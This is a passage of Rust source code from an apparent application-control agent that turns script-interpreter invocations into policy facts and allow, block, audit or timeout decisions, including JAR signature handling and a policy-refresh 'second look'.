//! Bridge from script adapter extractions to `palisade-policy` evaluation facts
//! and structured [`ScriptAdapterDecision`] outcomes (#93, #98, #103).

#![forbid(unsafe_code)]

use std::collections::BTreeMap;
use std::time::Instant;

use palisade_core::path::VolumeMap;
use palisade_fileid::identity::FileIdentity;
use palisade_fileid::script::jar::JarSigningState;
use palisade_policy::context::{EvaluationContext, ProcessContext, UserContext};
use palisade_policy::decision::{Outcome, ReasonCode, TraceId};
use palisade_policy::evaluate::{Evaluator, Subject};
use palisade_policy::facts::{
    ObjectFacts, PathFact, PathVariables, SignatureSource, SignerFact, SignerStatus,
};
use palisade_policy::mode::DeviceState;
use palisade_policy::model::{ControlLevel, Field, Mode, ObjectType, ScriptKind};
use palisade_policy::scripts::{
    CmdMode, EffectiveScriptMode, JavaMode, PythonMode, ScriptSettings, ScriptTypeId, TargetKind,
};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use super::adapters::{
    AdapterAction, AdapterExtraction, AdapterGuardFinding, AdapterVerdictInput, EnforcementSurface,
    GuardSeverity, ObfuscationFlag, ScriptAdapter, ScriptAdapterRegistry, ScriptInvocation,
    ScriptTarget, TimeoutAction, TimeoutPolicy, enforce_common,
};
use crate::facts::from_identity;

/// Full script-control event decision outcome taxonomy (#103).
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ScriptDecisionOutcome {
    /// Execution permitted by policy.
    Allowed,
    /// Execution denied prior to running any code.
    Blocked,
    /// Audit-mode observation: execution permitted, would have been blocked in enforce.
    WouldBlock,
    /// PowerShell execution permitted in Constrained Language Mode (CLM).
    Constrained,
    /// Audit-mode PowerShell observation: would have been constrained in enforce.
    WouldConstrain,
    /// Uncontrolled / unregistered script host observed.
    UncontrolledHost,
    /// User-mode fallback enforcement (`suspend + evaluate + terminate`).
    WeakEnforcement,
    /// Evaluation timed out and failed open (`timeout_allowed`).
    TimeoutAllowed,
    /// Evaluation timed out and failed closed (`timeout_blocked`).
    TimeoutBlocked,
}

impl ScriptDecisionOutcome {
    /// Returns `true` when this outcome stops execution.
    #[must_use]
    pub const fn stops_execution(self) -> bool {
        matches!(
            self,
            Self::Blocked | Self::WeakEnforcement | Self::TimeoutBlocked
        )
    }
}

/// Optional pre-resolved target identity facts supplied to [`ScriptFactsBridge`].
#[derive(Clone, Debug, Default)]
pub struct TargetIdentityOverride {
    /// Full `palisade-fileid` record for the target script file, if inspected.
    pub file_identity: Option<FileIdentity>,
    /// Explicit SHA-256 hex digest override (when `file_identity` is absent).
    pub sha256: Option<String>,
    /// Explicit verified signer publisher override (when `file_identity` is absent).
    pub signer_publisher: Option<String>,
    /// Explicit verified signer product override.
    pub signer_product: Option<String>,
    /// Explicit signer status override (defaults to `Valid` when `signer_publisher` is set).
    pub signer_status: Option<SignerStatus>,
    /// Optional PE/script `OriginalFileName`.
    pub original_filename: Option<String>,
}

/// Attribution metadata attached to a [`ScriptAdapterDecision`] (#93, #97, #103).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptAttribution {
    /// Adapter slug that processed the invocation (e.g. `wsh`, `mshta`, `python`).
    pub adapter_id: String,
    /// Matched processor ID from `ScriptRegistry`, if identified.
    pub processor_id: Option<String>,
    /// Interpreter executable path.
    pub processor_image_path: String,
    /// Interpreter on-disk filename.
    pub processor_file_name: String,
    /// Whether the interpreter was renamed relative to its `OriginalFileName`.
    pub processor_is_renamed: bool,
    /// Whether the interpreter ran outside its canonical install directories.
    pub processor_is_relocated: bool,
    /// Process ID.
    pub pid: u32,
    /// Process start timestamp in Unix milliseconds.
    pub start_time_ms: i64,
    /// User SID executing the script, if known.
    pub user_sid: Option<String>,
    /// Whether the executing user holds admin privileges.
    pub is_admin: bool,
    /// Declared parent image name, if known.
    pub parent_file_name: Option<String>,
    /// Spoof-aware creator image name, if known.
    pub creator_file_name: Option<String>,
    /// Out-of-tree logical parent image name, if known.
    pub logical_parent_file_name: Option<String>,
    /// Extracted target paths / URLs / module names.
    pub target_summaries: Vec<String>,
    /// Target SHA-256 digests observed (in target order).
    pub target_hashes: Vec<String>,
}

/// Evaluation verdict for one extracted [`ScriptTarget`].
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct TargetEvaluationVerdict {
    /// Telemetry-safe target label (inline/protocol source replaced by digest summary).
    pub target: String,
    /// Script type slug evaluated.
    pub script_type: String,
    /// Target kind (`file`, `url`, `inline_code`, etc.).
    pub kind: TargetKind,
    /// Effective script mode resolved for this target's script type.
    pub effective_mode: EffectiveScriptMode,
    /// Outcome for this individual target.
    pub outcome: ScriptDecisionOutcome,
    /// `true` when the denial came from a mandatory blocklist (`ReasonCode::MandatoryDeny`).
    #[serde(default)]
    pub is_mandatory_deny: bool,
    /// Matched policy rule ID, if any.
    pub matched_rule_id: Option<String>,
    /// Matched policy rule name, if any.
    pub matched_rule_name: Option<String>,
    /// Reason text.
    pub reason: String,
}

/// Final structured decision returned by [`ScriptFactsBridge::evaluate`] (#93, #98, #103).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptAdapterDecision {
    /// Overall decision outcome across all targets and adapter guards.
    pub outcome: ScriptDecisionOutcome,
    /// Concrete enforcement action for the host callback.
    pub action: AdapterAction,
    /// Primary script type slug for this invocation.
    pub script_type: String,
    /// Effective script mode applied.
    pub effective_mode: EffectiveScriptMode,
    /// Winning rule or guard identifier, if any.
    pub matched_rule_id: Option<String>,
    /// Human-readable rule or guard name, if any.
    pub matched_rule_name: Option<String>,
    /// Adapter guard findings raised during evaluation.
    pub guard_findings: Vec<AdapterGuardFinding>,
    /// Obfuscation flags detected on the command line or interpreter.
    pub obfuscation_flags: Vec<ObfuscationFlag>,
    /// Full attribution record for telemetry and audit logs.
    pub attribution: ScriptAttribution,
    /// Per-target verdicts (one per extracted script/transform/JAR target).
    pub target_verdicts: Vec<TargetEvaluationVerdict>,
    /// Whether a "second look" re-evaluation against a refreshed policy was performed (#93).
    pub second_look_performed: bool,
}

/// Maps a [`ScriptTypeId`] slug into `palisade_core::ObjectType`.
#[must_use]
pub fn object_type_for_script_type(script_type: &str) -> ObjectType {
    match script_type {
        ScriptTypeId::POWERSHELL => ObjectType::Script(ScriptKind::Powershell),
        ScriptTypeId::BATCH => ObjectType::Script(ScriptKind::Batch),
        ScriptTypeId::COMMAND => ObjectType::Script(ScriptKind::Cmd),
        ScriptTypeId::VBSCRIPT => ObjectType::Script(ScriptKind::Vbscript),
        ScriptTypeId::JSCRIPT => ObjectType::Script(ScriptKind::Jscript),
        ScriptTypeId::WSF => ObjectType::Script(ScriptKind::Wsf),
        ScriptTypeId::WINDOWS_SCRIPT_COMPONENT => ObjectType::Script(ScriptKind::Wsc),
        ScriptTypeId::PYTHON => ObjectType::Script(ScriptKind::Python),
        ScriptTypeId::JAVA_ARCHIVE => ObjectType::Script(ScriptKind::Java),
        ScriptTypeId::REGISTRY_SCRIPT => ObjectType::Script(ScriptKind::Reg),
        ScriptTypeId::WINDOWS_INSTALLER | ScriptTypeId::MSU => ObjectType::Installer,
        ScriptTypeId::COMPILED_HTML => ObjectType::CompiledHtml,
        ScriptTypeId::HTML_APPLICATION => ObjectType::HtmlApplication,
        ScriptTypeId::CONTROL_PANEL_APPLET => ObjectType::ControlPanelApplet,
        _ => ObjectType::Script(ScriptKind::Other),
    }
}

/// Converts a [`ScriptTarget`] plus optional identity/volume info into a
/// `(ObjectType, ObjectFacts)` pair ready for `palisade-policy` evaluation.
#[must_use]
pub fn build_script_object_facts(
    target: &ScriptTarget,
    identity: Option<&TargetIdentityOverride>,
    volumes: &VolumeMap,
) -> (ObjectType, ObjectFacts) {
    let object_type = if matches!(
        target.kind,
        TargetKind::InlineCode | TargetKind::ProtocolScript | TargetKind::Stdin
    ) {
        ObjectType::Command
    } else {
        object_type_for_script_type(&target.script_type)
    };

    let mut facts = if let Some(fi) = identity.and_then(|i| i.file_identity.as_ref()) {
        from_identity(fi, volumes).facts
    } else {
        ObjectFacts::new()
    };

    // Populate path fact if not already set from `FileIdentity`.
    if facts.path.is_none()
        && let Some(p) = target.resolved_path.as_ref().or(target.path.as_ref())
    {
        facts = facts.with_path(PathFact::new(p, volumes));
    }

    // Populate SHA-256 hash ONLY when `FileIdentity` did not already supply an inspected digest
    // (preserving authoritative inspected file identity over fallback overrides).
    if facts.get(Field::HashSha256).is_none()
        && let Some(sha) = identity
            .and_then(|i| i.sha256.as_deref())
            .or(target.content_hash.as_deref())
    {
        facts.set(Field::HashSha256, sha);
    }

    if facts.get(Field::MetaOriginalFilename).is_none()
        && let Some(orig) = identity.and_then(|i| i.original_filename.as_deref())
    {
        facts.set(Field::MetaOriginalFilename, orig);
    }

    // Populate signers from JAR PKCS#7 report if present and `facts.signers` is not already set.
    // Note: `JarSignerStatus::Valid` verifies PKCS#7 signature and manifest/entry digest integrity,
    // NOT certificate-chain trust against an OS root store. Keep archive integrity separate from
    // signer trust by emitting `SignerStatus::UntrustedRoot` unless chain trust was verified.
    if facts.signers.is_none()
        && let Some(ref jar) = target.jar_report
    {
        let mut jar_signers = Vec::new();
        for s in &jar.signers {
            let mut sf = SignerFact::new(SignerStatus::UntrustedRoot, SignatureSource::Embedded);
            if let Some(ref cert) = s.signer_cert {
                sf.publisher = Some(cert.subject.to_string());
                sf.issuer = Some(cert.issuer.to_string());
                sf.leaf_thumbprint_sha256 = Some(cert.sha256_thumbprint.to_string());
            }
            jar_signers.push(sf);
        }
        facts = facts.with_signers(jar_signers);
    }

    // Populate explicit signer override when provided.
    if facts.signers.is_none()
        && let Some(id) = identity
        && let Some(ref pub_name) = id.signer_publisher
    {
        let status = id.signer_status.unwrap_or(SignerStatus::Valid);
        let mut sf = SignerFact::new(status, SignatureSource::Embedded);
        sf.publisher = Some(pub_name.clone());
        facts = facts.with_signers(vec![sf]);
        if let Some(ref prod) = id.signer_product {
            facts.set(Field::MetaProductName, prod);
        }
    }

    (object_type, facts)
}

/// Converts a [`ScriptInvocation`] into a `palisade_policy::context::EvaluationContext`
/// carrying normalised command-line args, canonical parameters, decoded payloads,
/// user token state, and full parent/grandparent/creator/logical-parent lineage.
#[must_use]
pub fn build_script_evaluation_context(invocation: &ScriptInvocation) -> EvaluationContext {
    let image_hint = invocation
        .original_filename
        .as_deref()
        .or(Some(invocation.effective_file_name()));
    let mut process =
        ProcessContext::with_command_line_for_image(&invocation.command_line, image_hint);
    process.parent = invocation.parent.clone();
    process.grandparent = invocation.grandparent.clone();
    process.creator = invocation.creator.clone();
    process.logical_parent = invocation.logical_parent.clone();
    process.ancestors = invocation.ancestors.clone();

    let user = UserContext {
        sid: invocation.user_sid.clone(),
        account_name: invocation.user_account_name.clone(),
        groups: invocation.user_groups.clone(),
        is_admin: Some(invocation.is_admin),
        is_elevated: Some(invocation.is_elevated),
        ..UserContext::default()
    };

    EvaluationContext {
        user,
        process,
        ..EvaluationContext::default()
    }
}

/// End-to-end agent bridge connecting [`ScriptAdapterRegistry`] to a compiled
/// `palisade_policy::evaluate::Evaluator` (#93, #98).
#[derive(Debug)]
pub struct ScriptFactsBridge {
    adapters: ScriptAdapterRegistry,
    surface: EnforcementSurface,
    timeout: TimeoutPolicy,
}

impl ScriptFactsBridge {
    /// Creates a new bridge with the built-in adapter registry, kernel pre-create surface,
    /// and default 2,000 ms fail-closed timeout policy.
    #[must_use]
    pub fn builtin() -> Self {
        Self {
            adapters: ScriptAdapterRegistry::builtin(),
            surface: EnforcementSurface::KernelPreCreate,
            timeout: TimeoutPolicy::default(),
        }
    }

    /// Creates a bridge with a custom [`ScriptAdapterRegistry`].
    #[must_use]
    pub fn with_registry(adapters: ScriptAdapterRegistry) -> Self {
        Self {
            adapters,
            surface: EnforcementSurface::KernelPreCreate,
            timeout: TimeoutPolicy::default(),
        }
    }

    /// Configures the active [`EnforcementSurface`].
    #[must_use]
    pub const fn with_surface(mut self, surface: EnforcementSurface) -> Self {
        self.surface = surface;
        self
    }

    /// Configures the [`TimeoutPolicy`].
    #[must_use]
    pub const fn with_timeout(mut self, timeout: TimeoutPolicy) -> Self {
        self.timeout = timeout;
        self
    }

    /// Evaluates a timeout condition according to `effective_mode` and [`TimeoutPolicy`] (#93).
    #[must_use]
    pub fn decide_timeout(
        &self,
        invocation: &ScriptInvocation,
        script_type: &str,
        effective_mode: EffectiveScriptMode,
    ) -> ScriptAdapterDecision {
        let fail_closed = effective_mode == EffectiveScriptMode::Enforce
            && self.timeout.on_timeout == TimeoutAction::FailClosed;
        let (outcome, action) = if fail_closed {
            let reason = format!(
                "Script evaluation exceeded {} ms timeout budget (fail-closed).",
                self.timeout.timeout_ms
            );
            (
                ScriptDecisionOutcome::TimeoutBlocked,
                enforce_common(
                    AdapterVerdictInput::Deny {
                        rule_id: Some("script.evaluation_timeout".to_owned()),
                        reason,
                        custom_message: None,
                    },
                    effective_mode,
                    self.surface,
                ),
            )
        } else {
            (ScriptDecisionOutcome::TimeoutAllowed, AdapterAction::Allow)
        };
        ScriptAdapterDecision {
            outcome,
            action,
            script_type: script_type.to_owned(),
            effective_mode,
            matched_rule_id: Some("script.evaluation_timeout".to_owned()),
            matched_rule_name: Some("Script evaluation timeout".to_owned()),
            guard_findings: Vec::new(),
            obfuscation_flags: Vec::new(),
            attribution: ScriptAttribution {
                adapter_id: "timeout".to_owned(),
                processor_id: None,
                processor_image_path: invocation.image_path.clone(),
                processor_file_name: invocation.effective_file_name().to_owned(),
                processor_is_renamed: false,
                processor_is_relocated: false,
                pid: invocation.pid,
                start_time_ms: invocation.start_time_ms,
                user_sid: invocation.user_sid.clone(),
                is_admin: invocation.is_admin,
                parent_file_name: invocation.parent.file_name.clone(),
                creator_file_name: invocation.creator.file_name.clone(),
                logical_parent_file_name: invocation.logical_parent.file_name.clone(),
                target_summaries: Vec::new(),
                target_hashes: Vec::new(),
            },
            target_verdicts: Vec::new(),
            second_look_performed: false,
        }
    }

    /// Evaluates `invocation` against `evaluator`, `settings`, and `device_state`.
    ///
    /// If `second_look` is provided and the initial evaluation yields a non-mandatory
    /// deny, the bridge invokes `second_look` once to fetch a freshest policy evaluator
    /// and re-evaluates before returning a final deny (#93).
    #[must_use]
    #[allow(clippy::too_many_arguments)]
    pub fn evaluate<'a>(
        &self,
        invocation: &ScriptInvocation,
        target_identities: &BTreeMap<String, TargetIdentityOverride>,
        settings: &ScriptSettings,
        evaluator: &Evaluator<'_>,
        variables: &PathVariables,
        volumes: &VolumeMap,
        device_state: &DeviceState,
        trace_id: TraceId,
        second_look: Option<&'a dyn Fn() -> Option<&'a Evaluator<'a>>>,
    ) -> ScriptAdapterDecision {
        let started = Instant::now();
        let deadline = self.timeout.duration();
        self.evaluate_with_expiry(
            invocation,
            target_identities,
            settings,
            evaluator,
            variables,
            volumes,
            device_state,
            trace_id,
            second_look,
            &mut || started.elapsed() >= deadline,
        )
    }

    #[allow(clippy::too_many_arguments)]
    fn evaluate_with_expiry<'a>(
        &self,
        invocation: &ScriptInvocation,
        target_identities: &BTreeMap<String, TargetIdentityOverride>,
        settings: &ScriptSettings,
        evaluator: &Evaluator<'_>,
        variables: &PathVariables,
        volumes: &VolumeMap,
        device_state: &DeviceState,
        trace_id: TraceId,
        second_look: Option<&'a dyn Fn() -> Option<&'a Evaluator<'a>>>,
        is_expired: &mut dyn FnMut() -> bool,
    ) -> ScriptAdapterDecision {
        let Some((adapter, proc_match)) = self.adapters.resolve(invocation) else {
            return ScriptAdapterDecision {
                outcome: ScriptDecisionOutcome::UncontrolledHost,
                action: AdapterAction::Allow,
                script_type: "unknown".to_owned(),
                effective_mode: EffectiveScriptMode::Disabled,
                matched_rule_id: None,
                matched_rule_name: None,
                guard_findings: Vec::new(),
                obfuscation_flags: Vec::new(),
                attribution: ScriptAttribution {
                    adapter_id: "uncontrolled".to_owned(),
                    processor_id: None,
                    processor_image_path: invocation.image_path.clone(),
                    processor_file_name: invocation.effective_file_name().to_owned(),
                    processor_is_renamed: false,
                    processor_is_relocated: false,
                    pid: invocation.pid,
                    start_time_ms: invocation.start_time_ms,
                    user_sid: invocation.user_sid.clone(),
                    is_admin: invocation.is_admin,
                    parent_file_name: invocation.parent.file_name.clone(),
                    creator_file_name: invocation.creator.file_name.clone(),
                    logical_parent_file_name: invocation.logical_parent.file_name.clone(),
                    target_summaries: Vec::new(),
                    target_hashes: Vec::new(),
                },
                target_verdicts: Vec::new(),
                second_look_performed: false,
            };
        };

        let extraction = adapter.extract(invocation, proc_match);
        let mut base_guard_findings =
            adapter.evaluate_policy_guards(invocation, &extraction, settings);
        sanitize_guard_reasons(&mut base_guard_findings, &extraction.targets);

        let primary_type = extraction.targets.first().map_or_else(
            || adapter.default_script_type().to_owned(),
            |t| t.script_type.clone(),
        );
        let effective_mode = resolve_mode(settings, &primary_type);
        let timeout_effective_mode = strictest_affected_mode(
            settings,
            &primary_type,
            &extraction.targets,
            &base_guard_findings,
        );

        let context = build_script_evaluation_context(invocation);

        let mut active_evaluator = evaluator;
        let mut second_look_performed = false;
        let mut guard_findings = base_guard_findings.clone();
        apply_java_signed_only_hash_exemption(
            &mut guard_findings,
            &extraction,
            target_identities,
            volumes,
            settings,
            active_evaluator,
            variables,
            &context,
            device_state,
            trace_id,
        );

        let attribution = ScriptAttribution {
            adapter_id: extraction.adapter_id.clone(),
            processor_id: extraction
                .processor_match
                .as_ref()
                .map(|m| m.processor_id.clone()),
            processor_image_path: invocation.image_path.clone(),
            processor_file_name: invocation.effective_file_name().to_owned(),
            processor_is_renamed: extraction
                .processor_match
                .as_ref()
                .is_some_and(|m| m.is_renamed),
            processor_is_relocated: extraction
                .processor_match
                .as_ref()
                .is_some_and(|m| m.is_relocated),
            pid: invocation.pid,
            start_time_ms: invocation.start_time_ms,
            user_sid: invocation.user_sid.clone(),
            is_admin: invocation.is_admin,
            parent_file_name: invocation.parent.file_name.clone(),
            creator_file_name: invocation.creator.file_name.clone(),
            logical_parent_file_name: invocation.logical_parent.file_name.clone(),
            target_summaries: extraction
                .targets
                .iter()
                .map(telemetry_target_label)
                .collect(),
            target_hashes: extraction
                .targets
                .iter()
                .filter_map(|t| t.content_hash.clone())
                .collect(),
        };

        let obfuscation_flags: Vec<ObfuscationFlag> =
            extraction.obfuscation_flags.iter().copied().collect();

        // Evaluate EVERY guard finding's effective mode so an audit-mode guard never hides
        // an enforcing guard or skips target enforcement.
        let (mut strongest_stopping_guard, mut audit_guard_candidate) =
            classify_guards(adapter.as_ref(), &guard_findings, settings, self.surface);

        // Mandatory stopping guards deny immediately; non-mandatory stopping guards
        // (such as policy-dependent `java.unsigned_or_invalid_jar`) get a second-look
        // policy refresh first so newly approved hashes can take effect.
        if let Some((is_mandatory, guard_idx, guard_mode, _)) = strongest_stopping_guard
            && !is_mandatory
            && let Some(refresh_fn) = second_look
        {
            let guard_script_type = guard_findings[guard_idx].script_type.clone();
            let refreshed_eval = refresh_fn();
            if is_expired() {
                let effective_timeout_mode = stricter_mode(timeout_effective_mode, guard_mode);
                let timeout_script_type =
                    if mode_rank(guard_mode) >= mode_rank(timeout_effective_mode) {
                        guard_script_type.as_str()
                    } else {
                        primary_type.as_str()
                    };
                return self.decide_timeout(
                    invocation,
                    timeout_script_type,
                    effective_timeout_mode,
                );
            }
            if let Some(fresh_eval) = refreshed_eval {
                second_look_performed = true;
                active_evaluator = fresh_eval;
                guard_findings = base_guard_findings.clone();
                apply_java_signed_only_hash_exemption(
                    &mut guard_findings,
                    &extraction,
                    target_identities,
                    volumes,
                    settings,
                    active_evaluator,
                    variables,
                    &context,
                    device_state,
                    trace_id,
                );
                let reclassified =
                    classify_guards(adapter.as_ref(), &guard_findings, settings, self.surface);
                strongest_stopping_guard = reclassified.0;
                audit_guard_candidate = reclassified.1;
            }
        }

        if let Some((_, guard_idx, guard_mode, action)) = strongest_stopping_guard {
            let guard = &guard_findings[guard_idx];
            let outcome = outcome_from_action(&action);
            let script_type = guard.script_type.clone();
            let guard_id = guard.guard_id.clone();
            let guard_reason = guard.reason.clone();
            return ScriptAdapterDecision {
                outcome,
                action,
                script_type,
                effective_mode: guard_mode,
                matched_rule_id: Some(guard_id),
                matched_rule_name: Some(guard_reason),
                guard_findings,
                obfuscation_flags,
                attribution,
                target_verdicts: Vec::new(),
                second_look_performed,
            };
        }

        if is_expired() {
            return self.decide_timeout(invocation, &primary_type, timeout_effective_mode);
        }

        let initial_eval = evaluate_targets(
            &extraction.targets,
            target_identities,
            settings,
            active_evaluator,
            variables,
            volumes,
            &context,
            device_state,
            trace_id,
            is_expired,
        );
        if initial_eval.timed_out {
            if let Some(blocking_dec) = completed_block_on_timeout(
                adapter.as_ref(),
                self.surface,
                self.timeout.on_timeout,
                &initial_eval.verdicts,
                guard_findings,
                obfuscation_flags,
                attribution,
                second_look_performed,
            ) {
                return blocking_dec;
            }
            return self.decide_timeout(invocation, &primary_type, timeout_effective_mode);
        }
        let mut target_verdicts = initial_eval.verdicts;

        // Only a mandatory verdict that actually STOPS execution suppresses second-look
        // refresh; an Audit-mode mandatory hit (`WouldBlock`) must not suppress refresh
        // for an ordinary Enforce deny.
        let has_mandatory_blocking_deny = target_verdicts
            .iter()
            .any(|v| v.is_mandatory_deny && v.outcome.stops_execution());
        let has_ordinary_deny = !has_mandatory_blocking_deny
            && target_verdicts.iter().any(|v| {
                matches!(
                    v.outcome,
                    ScriptDecisionOutcome::Blocked | ScriptDecisionOutcome::WouldBlock
                )
            });
        if !second_look_performed
            && has_ordinary_deny
            && let Some(refresh_fn) = second_look
        {
            let refreshed_eval = refresh_fn();
            if is_expired() {
                if let Some(blocking_dec) = completed_block_on_timeout(
                    adapter.as_ref(),
                    self.surface,
                    self.timeout.on_timeout,
                    &target_verdicts,
                    guard_findings,
                    obfuscation_flags,
                    attribution,
                    second_look_performed,
                ) {
                    return blocking_dec;
                }
                return self.decide_timeout(invocation, &primary_type, timeout_effective_mode);
            }
            if let Some(fresh_eval) = refreshed_eval {
                second_look_performed = true;
                // Recompute policy-dependent guard exemptions against the SAME refreshed
                // evaluator snapshot before replacing target verdicts.
                guard_findings = base_guard_findings;
                apply_java_signed_only_hash_exemption(
                    &mut guard_findings,
                    &extraction,
                    target_identities,
                    volumes,
                    settings,
                    fresh_eval,
                    variables,
                    &context,
                    device_state,
                    trace_id,
                );
                let (refreshed_stop, refreshed_audit) =
                    classify_guards(adapter.as_ref(), &guard_findings, settings, self.surface);
                audit_guard_candidate = refreshed_audit;
                if let Some((_, guard_idx, guard_mode, action)) = refreshed_stop {
                    let guard = &guard_findings[guard_idx];
                    let outcome = outcome_from_action(&action);
                    let script_type = guard.script_type.clone();
                    let guard_id = guard.guard_id.clone();
                    let guard_reason = guard.reason.clone();
                    return ScriptAdapterDecision {
                        outcome,
                        action,
                        script_type,
                        effective_mode: guard_mode,
                        matched_rule_id: Some(guard_id),
                        matched_rule_name: Some(guard_reason),
                        guard_findings,
                        obfuscation_flags,
                        attribution,
                        target_verdicts: Vec::new(),
                        second_look_performed,
                    };
                }

                let refreshed = evaluate_targets(
                    &extraction.targets,
                    target_identities,
                    settings,
                    fresh_eval,
                    variables,
                    volumes,
                    &context,
                    device_state,
                    trace_id,
                    is_expired,
                );
                if refreshed.timed_out {
                    // Combine already-refreshed verdicts with any un-refreshed initial
                    // verdicts so a second-look timeout under `FailOpen` never turns an
                    // un-refreshed initial `Blocked` target into `TimeoutAllowed`.
                    let mut combined_verdicts = refreshed.verdicts;
                    let refreshed_count = combined_verdicts.len();
                    combined_verdicts.extend(target_verdicts.into_iter().skip(refreshed_count));
                    if let Some(blocking_dec) = completed_block_on_timeout(
                        adapter.as_ref(),
                        self.surface,
                        self.timeout.on_timeout,
                        &combined_verdicts,
                        guard_findings,
                        obfuscation_flags,
                        attribution,
                        second_look_performed,
                    ) {
                        return blocking_dec;
                    }
                    return self.decide_timeout(invocation, &primary_type, timeout_effective_mode);
                }
                target_verdicts = refreshed.verdicts;
            }
        }

        // Worst verdict across all targets wins (e.g. an unapproved .mst transform blocks
        // even if the base .msi is allowed, #98).
        if let Some(blocking) = target_verdicts
            .iter()
            .find(|v| v.outcome == ScriptDecisionOutcome::Blocked)
        {
            let action = adapter.enforce(
                AdapterVerdictInput::Deny {
                    rule_id: blocking.matched_rule_id.clone(),
                    reason: blocking.reason.clone(),
                    custom_message: None,
                },
                blocking.effective_mode,
                self.surface,
            );
            let outcome = outcome_from_action(&action);
            return ScriptAdapterDecision {
                outcome,
                action,
                script_type: blocking.script_type.clone(),
                effective_mode: blocking.effective_mode,
                matched_rule_id: blocking.matched_rule_id.clone(),
                matched_rule_name: blocking.matched_rule_name.clone(),
                guard_findings,
                obfuscation_flags,
                attribution,
                target_verdicts,
                second_look_performed,
            };
        }

        // No stopping target verdict: honor any audit-mode guard candidate before target audit.
        if let Some((guard_idx, guard_mode, action)) = audit_guard_candidate {
            let guard = &guard_findings[guard_idx];
            let script_type = guard.script_type.clone();
            let guard_id = guard.guard_id.clone();
            let guard_reason = guard.reason.clone();
            return ScriptAdapterDecision {
                outcome: ScriptDecisionOutcome::WouldBlock,
                action,
                script_type,
                effective_mode: guard_mode,
                matched_rule_id: Some(guard_id),
                matched_rule_name: Some(guard_reason),
                guard_findings,
                obfuscation_flags,
                attribution,
                target_verdicts,
                second_look_performed,
            };
        }

        if let Some(would_block) = target_verdicts
            .iter()
            .find(|v| v.outcome == ScriptDecisionOutcome::WouldBlock)
        {
            let action = AdapterAction::AuditWouldBlock {
                rule_id: would_block.matched_rule_id.clone(),
                reason: would_block.reason.clone(),
            };
            return ScriptAdapterDecision {
                outcome: ScriptDecisionOutcome::WouldBlock,
                action,
                script_type: would_block.script_type.clone(),
                effective_mode: would_block.effective_mode,
                matched_rule_id: would_block.matched_rule_id.clone(),
                matched_rule_name: would_block.matched_rule_name.clone(),
                guard_findings,
                obfuscation_flags,
                attribution,
                target_verdicts,
                second_look_performed,
            };
        }

        let first_rule_id = target_verdicts
            .first()
            .and_then(|v| v.matched_rule_id.clone());
        let first_rule_name = target_verdicts
            .first()
            .and_then(|v| v.matched_rule_name.clone());

        ScriptAdapterDecision {
            outcome: ScriptDecisionOutcome::Allowed,
            action: AdapterAction::Allow,
            script_type: primary_type,
            effective_mode,
            matched_rule_id: first_rule_id,
            matched_rule_name: first_rule_name,
            guard_findings,
            obfuscation_flags,
            attribution,
            target_verdicts,
            second_look_performed,
        }
    }
}

type StoppingGuardHit = (bool, usize, EffectiveScriptMode, AdapterAction);
type AuditGuardHit = (usize, EffectiveScriptMode, AdapterAction);

fn classify_guards(
    adapter: &dyn ScriptAdapter,
    guard_findings: &[AdapterGuardFinding],
    settings: &ScriptSettings,
    surface: EnforcementSurface,
) -> (Option<StoppingGuardHit>, Option<AuditGuardHit>) {
    let mut strongest_stopping: Option<StoppingGuardHit> = None;
    let mut audit_candidate: Option<AuditGuardHit> = None;

    for (idx, guard) in guard_findings.iter().enumerate() {
        let guard_mode = resolve_mode(settings, &guard.script_type);
        let action = adapter.enforce(
            AdapterVerdictInput::Deny {
                rule_id: Some(guard.guard_id.clone()),
                reason: guard.reason.clone(),
                custom_message: None,
            },
            guard_mode,
            surface,
        );
        let outcome = outcome_from_action(&action);
        if outcome.stops_execution() {
            let replace = match &strongest_stopping {
                None => true,
                Some((prev_mandatory, _, _, _)) => !prev_mandatory && guard.mandatory_block,
            };
            if replace {
                strongest_stopping = Some((guard.mandatory_block, idx, guard_mode, action));
            }
        } else if outcome == ScriptDecisionOutcome::WouldBlock && audit_candidate.is_none() {
            audit_candidate = Some((idx, guard_mode, action));
        }
    }
    (strongest_stopping, audit_candidate)
}

/// Removes `java.unsigned_or_invalid_jar` in `JavaMode::SignedOnly` ONLY when every
/// `.jar` target that failed signature verification has an explicit affirmative
/// hash-based `Allow` approval for its supplied SHA-256 digest (#98).
///
/// Validly signed JARs satisfy `SignedOnly` without requiring a hash exception.
/// Catch-all allows, audit-mode denies, `AllowedAudit`, and `AllowedOverride`
/// NEVER qualify as an explicit hash approval.
#[allow(clippy::too_many_arguments)]
fn apply_java_signed_only_hash_exemption(
    guard_findings: &mut Vec<AdapterGuardFinding>,
    extraction: &AdapterExtraction,
    target_identities: &BTreeMap<String, TargetIdentityOverride>,
    volumes: &VolumeMap,
    settings: &ScriptSettings,
    evaluator: &Evaluator<'_>,
    variables: &PathVariables,
    context: &EvaluationContext,
    device_state: &DeviceState,
    trace_id: TraceId,
) {
    if settings.java.mode != JavaMode::SignedOnly
        || !guard_findings
            .iter()
            .any(|g| g.guard_id == "java.unsigned_or_invalid_jar")
    {
        return;
    }

    let enforce_state = DeviceState {
        mode: Mode::Enforce,
        connectivity: device_state.connectivity,
        session: None,
        lockdown: device_state.lockdown,
    };

    let all_unsigned_jars_explicitly_hash_allowed = extraction
        .targets
        .iter()
        .filter(|t| {
            t.kind == TargetKind::File
                && (t
                    .resolved_path
                    .as_deref()
                    .is_some_and(|p| p.to_ascii_lowercase().ends_with(".jar"))
                    || t.raw.to_ascii_lowercase().ends_with(".jar"))
        })
        // Validly signed JARs already satisfy SignedOnly without a hash rule.
        .filter(|t| {
            !t.jar_report
                .as_ref()
                .is_some_and(|r| r.signing_state == JarSigningState::Valid)
        })
        .all(|t| {
            // Use the EXACT authoritative digest precedence as `build_script_object_facts`:
            // inspected `FileIdentity` SHA-256 first, then explicit identity override, then fallback bytes hash.
            let identity = lookup_identity(target_identities, t);
            let Some(sha) = authoritative_target_sha256(t, identity, volumes) else {
                return false;
            };
            is_explicit_hash_allow(
                evaluator,
                &sha,
                variables,
                context,
                &enforce_state,
                trace_id,
            )
        });

    if all_unsigned_jars_explicitly_hash_allowed {
